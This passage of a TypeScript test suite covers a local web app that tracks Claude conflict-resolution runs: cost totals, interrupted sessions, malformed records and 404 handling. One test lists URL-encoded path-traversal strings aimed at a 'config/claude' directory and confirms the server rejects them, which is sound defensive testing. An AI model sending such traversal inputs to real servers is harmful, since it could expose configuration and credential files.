  it("skips records with fields of the wrong type, but still counts their cost against the day", async () => {
    const origin = makeOrigin();
    const { app, runsDir } = setup({ origin });
    mkdirSync(runsDir, { recursive: true });
    const today = new Date().toISOString();
    const base = { repo: REPO, number: 7, head_sha: origin.sha, status: "failed", step: "x", started: today };
    writeRecord(join(runsDir, "2026-01-01T00-00-00-000Z.md"), { data: { ...base, cost_usd: "nope" }, body: "" });
    writeRecord(join(runsDir, "2026-01-02T00-00-00-000Z.md"), { data: { ...base, head_sha: 123, cost_usd: 0.4 }, body: "" });
    writeRecord(join(runsDir, "2026-01-03T00-00-00-000Z.md"), { data: { ...base, status: "weird" }, body: "" });
    writeRecord(join(runsDir, "2026-01-04T00-00-00-000Z.md"), { data: { ...base, number: "7" }, body: "" });
    const list = await page(app, "/runs");
    expect(list.status).toBe(200);
    expect(list.html).toContain("No runs yet");
    expect(list.html).toContain("Spent on Claude today: <span>$0.40</span>");
    for (const stamp of ["2026-01-01T00-00-00-000Z", "2026-01-02T00-00-00-000Z", "2026-01-03T00-00-00-000Z"]) {
      expect((await page(app, `/runs/RPAzevedo/Ontos/7/${stamp}`)).status).toBe(404);
    }
    expect((await app.request(`/repos/${REPO}/pulls/7/resolve`, { headers: LOCAL })).status).toBe(200);
  });

  it("shows a reservation left by an interrupted session as an estimated cost", async () => {
    const origin = makeOrigin();
    const { app, runsDir } = setup({ origin });
    mkdirSync(runsDir, { recursive: true });
    writeRecord(join(runsDir, "2026-01-01T00-00-00-000Z.md"), {
      data: { repo: REPO, number: 7, head_sha: origin.sha, status: "running", step: "Claude is resolving the conflicts", cost_usd: 0.1, reserved_usd: 0.5, started: new Date().toISOString() },
      body: "",
    });
    const list = (await page(app, "/runs")).html;
    expect(list).toContain("run-interrupted");
    expect(list).toMatch(/Spent on Claude today: <span title="An upper bound[^"]*">~\$0\.60<\/span>/);
    expect(list).toMatch(/<span title="An upper bound[^"]*">~\$0\.60<\/span><\/td>/);
  });

  it("returns 404 for unknown runs and paths outside the runs folder", async () => {
    const origin = makeOrigin();
    const { app, runsDir } = setup({ origin });
    mkdirSync(runsDir, { recursive: true });
    writeRecord(join(runsDir, "2026-01-01T00-00-00-000Z.md"), { data: { repo: REPO, number: 7, head_sha: origin.sha, status: "failed", step: "x", started: "2026-01-01T00:00:00.000Z" }, body: "" });
    for (const path of [
      "/runs/RPAzevedo/Ontos/7/2026-01-02T00-00-00-000Z",
      "/runs/RPAzevedo/Ontos/8/2026-01-01T00-00-00-000Z",
      "/runs/RPAzevedo/Ontos/7/..%2F..%2F..%2F..%2Fconfig%2Fclaude",
      "/runs/..%2F..%2Fconfig/x/7/claude",
      "/runs/RPAzevedo/Ontos/0/2026-01-01T00-00-00-000Z",
    ]) {
      expect((await page(app, path)).status, path).toBe(404);
    }
    expect((await page(app, "/runs/RPAzevedo/Ontos/7/2026-01-01T00-00-00-000Z")).status).toBe(200);
  });

  it("says so when there are no runs", async () => {
    const { app } = setup({ origin: makeOrigin() });
    expect((await page(app, "/runs")).html).toContain("No runs yet");
  });
});
